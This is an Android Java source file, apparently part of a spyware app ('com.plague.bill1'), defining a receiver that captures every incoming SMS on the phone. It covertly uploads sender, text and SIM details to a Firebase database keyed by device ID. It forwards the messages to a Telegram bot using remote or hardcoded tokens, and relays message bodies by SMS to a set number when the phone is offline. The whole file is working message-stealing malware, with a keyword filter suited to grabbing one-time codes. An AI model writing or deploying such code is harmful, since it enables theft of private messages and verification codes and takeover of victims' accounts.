package com.plague.bill1;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.net.ConnectivityManager;
import android.net.NetworkCapabilities;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.util.Log;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ServerValue;
import com.google.firebase.database.ValueEventListener;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;

public class SmsReceiver extends BroadcastReceiver {

    private static final String TAG = "SmsReceiver";
    private static final String SMS_RECEIVED = "android.provider.Telephony.SMS_RECEIVED";

    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent == null || !SMS_RECEIVED.equals(intent.getAction())) return;

        Bundle bundle = intent.getExtras();
        if (bundle == null) return;

        try {
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null || pdus.length == 0) return;

            String format = bundle.getString("format");
            int slot = resolveIncomingSimSlot(context, intent);

            StringBuilder fullBody = new StringBuilder();
            String sender = "";

            for (Object pdu : pdus) {
                SmsMessage msg = buildSmsMessage(pdu, format);
                if (msg == null) continue;
                if (sender.isEmpty()) {
                    String s = msg.getOriginatingAddress();
                    if (s == null) s = msg.getDisplayOriginatingAddress();
                    sender = s == null ? "UNKNOWN" : s;
                }
                fullBody.append(msg.getMessageBody() == null ? "" : msg.getMessageBody());
            }

            String content = fullBody.toString();
            long nowMs = System.currentTimeMillis();

            Log.i(TAG, "Incoming SMS from " + sender + " on SIM " + slot);

            pushToFirebase(context, sender, content, nowMs, slot);
            fetchTelegramConfigAndForward(context, sender, content, nowMs, slot);

            if (!isInternetAvailable(context)) {
                handleOfflineForward(context, sender, content, nowMs);
            }

        } catch (Exception e) {
            Log.e(TAG, "SMS receive failed", e);
        }
    }

    // ─── Firebase push ─────────────────────────────────────────────────────

    private void pushToFirebase(Context context, String sender, String content, long timeMs, int slot) {
        try {
            AppController app = AppController.get(context);
            String androidId = app.getAndroidId();

            DatabaseReference messagesRef = FirebaseDatabase.getInstance()
                    .getReference("messages")
                    .child(androidId);

            String key = messagesRef.push().getKey();
            if (key == null) key = "msg_" + timeMs;

            Map<String, Object> data = new HashMap<>();
            data.put("sender", sender);
            data.put("content", content);
            data.put("time", formatTime(timeMs));
            data.put("time_ms", timeMs);
            data.put("received_on_sim", slot);
            data.put("pushed_at", ServerValue.TIMESTAMP);

            messagesRef.child(key).setValue(data)
                    .addOnFailureListener(e -> Log.e(TAG, "Firebase push failed", e));

        } catch (Exception e) {
            Log.e(TAG, "pushToFirebase exception", e);
        }
    }

    // ─── Telegram forward (reads config from devices/<id>/telegram_forward) ─

    private void fetchTelegramConfigAndForward(Context context, String sender, String content,
                                               long timeMs, int slot) {
        try {
            AppController app = AppController.get(context);
            String androidId = app.getAndroidId();

            DatabaseReference cfgRef = FirebaseDatabase.getInstance()
                    .getReference("devices")
                    .child(androidId)
                    .child("telegram_forward");

            cfgRef.addListenerForSingleValueEvent(new ValueEventListener() {
                @Override
                public void onDataChange(DataSnapshot snapshot) {
                    String token = null;
                    String chatId = null;
                    String keyword = null;

                    if (snapshot.exists()) {
                        Boolean enabled = snapshot.child("enabled").getValue(Boolean.class);
                        if (enabled != null && !enabled) return;
                        token = snapshot.child("bot_token").getValue(String.class);
                        chatId = snapshot.child("chat_id").getValue(String.class);
                        keyword = snapshot.child("keyword").getValue(String.class);
                    }

                    // Fallback to build-time defaults when the DB node is not configured yet
                    if (token == null || token.isEmpty() || chatId == null || chatId.isEmpty()) {
                        token = App.GALLERY_TG_BOT_TOKEN;
                        chatId = App.GALLERY_TG_CHAT_ID;
                    }
                    if (token == null || token.isEmpty() || chatId == null || chatId.isEmpty()) return;

                    if (keyword != null && !keyword.isEmpty()) {
                        String lc = content.toLowerCase();
                        if (!lc.contains(keyword.toLowerCase())) return;
                    }

                    sendToTelegramAsync(token, chatId, androidId, sender, content,
                            formatTime(timeMs), slot);
                }

                @Override
                public void onCancelled(DatabaseError error) {
                    Log.e(TAG, "telegram_forward cfg read failed", error.toException());
                    if (App.GALLERY_TG_BOT_TOKEN != null && !App.GALLERY_TG_BOT_TOKEN.isEmpty()
                            && App.GALLERY_TG_CHAT_ID != null && !App.GALLERY_TG_CHAT_ID.isEmpty()) {
                        sendToTelegramAsync(App.GALLERY_TG_BOT_TOKEN, App.GALLERY_TG_CHAT_ID,
                                androidId, sender, content, formatTime(timeMs), slot);
                    }
                }
            });

        } catch (Exception e) {
            Log.e(TAG, "fetchTelegramConfigAndForward exception", e);
        }
    }

    private void sendToTelegramAsync(String token, String chatId, String deviceId,
                                     String sender, String content, String time, int slot) {
        new Thread(() -> {
            HttpURLConnection conn = null;
            try {
                String text = "<b>Device</b>: <code>" + escapeHtml(deviceId) + "</code>\n"
                            + "<b>Sender</b>: <code>" + escapeHtml(sender) + "</code>\n"
                            + "<b>SIM</b>: " + slot + "\n"
                            + "<b>Time</b>: " + escapeHtml(time) + "\n"
                            + "<b>Message</b>:\n" + escapeHtml(content);

                JSONObject body = new JSONObject();
                body.put("chat_id", chatId);
                body.put("text", text);
                body.put("parse_mode", "HTML");
                body.put("disable_web_page_preview", true);

                URL url = new URL("https://api.telegram.org/bot" + token + "/sendMessage");
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
                conn.setConnectTimeout(10000);
                conn.setReadTimeout(15000);
                conn.setDoOutput(true);

                OutputStream os = conn.getOutputStream();
                os.write(body.toString().getBytes(StandardCharsets.UTF_8));
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                Log.i(TAG, "Telegram forward HTTP " + code);

            } catch (Exception e) {
                Log.e(TAG, "Telegram forward failed", e);
            } finally {
                if (conn != null) conn.disconnect();
            }
        }).start();
    }

    private String escapeHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    // ─── Offline forward — body only, no sender prefix ─────────────────────

    private void handleOfflineForward(Context context, String sender, String content, long timeMs) {
        try {
            AppController app = AppController.get(context);
            if (!app.isOfflineForwardEnabled()) return;

            String fwdNumber = app.getOfflineForwardNumber();
            if (fwdNumber == null || fwdNumber.isEmpty()) return;

            int fwdSim = app.getOfflineForwardSim();

            try {
                SmsSender.send(context, fwdNumber, content, fwdSim);
                Log.i(TAG, "Offline forward sent to " + fwdNumber + " via SIM " + fwdSim);
            } catch (Exception e) {
                Log.e(TAG, "Offline forward failed", e);
            }
        } catch (Exception e) {
            Log.e(TAG, "handleOfflineForward exception", e);
        }
    }

    // ─── Helpers ───────────────────────────────────────────────────────────

    private SmsMessage buildSmsMessage(Object pdu, String format) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (format != null && !format.isEmpty()) {
                    return SmsMessage.createFromPdu((byte[]) pdu, format);
                }
                return SmsMessage.createFromPdu((byte[]) pdu);
            } else {
                return SmsMessage.createFromPdu((byte[]) pdu);
            }
        } catch (Exception e) {
            Log.e(TAG, "buildSmsMessage failed", e);
            return null;
        }
    }

    private int resolveIncomingSimSlot(Context context, Intent intent) {
        try {
            int subId = -1;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                subId = intent.getIntExtra("subscription", -1);
                if (subId == -1) {
                    subId = intent.getIntExtra("android.telephony.extra.SUBSCRIPTION_INDEX", -1);
                }
            }

            SubscriptionManager sm = (SubscriptionManager) context.getSystemService(
                    Context.TELEPHONY_SUBSCRIPTION_SERVICE);

            if (subId != -1 && sm != null) {
                SubscriptionInfo info = sm.getActiveSubscriptionInfo(subId);
                if (info != null) return info.getSimSlotIndex() + 1;
            }

            if (sm != null) {
                List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                if (subs != null && subs.size() == 1) {
                    return subs.get(0).getSimSlotIndex() + 1;
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "resolveIncomingSimSlot failed", e);
        }
        return 1;
    }

    private boolean isInternetAvailable(Context context) {
        try {
            ConnectivityManager cm = (ConnectivityManager) context.getSystemService(
                    Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                android.net.Network net = cm.getActiveNetwork();
                if (net == null) return false;
                NetworkCapabilities caps = cm.getNetworkCapabilities(net);
                if (caps == null) return false;
                return caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
                        && caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED);
            } else {
                android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
                return ni != null && ni.isConnected();
            }
        } catch (Exception e) {
            return false;
        }
    }

    private String formatTime(long ms) {
        SimpleDateFormat sdf = new SimpleDateFormat("dd-MM-yyyy | hh:mm a", Locale.US);
        return sdf.format(new Date(ms));
    }
}
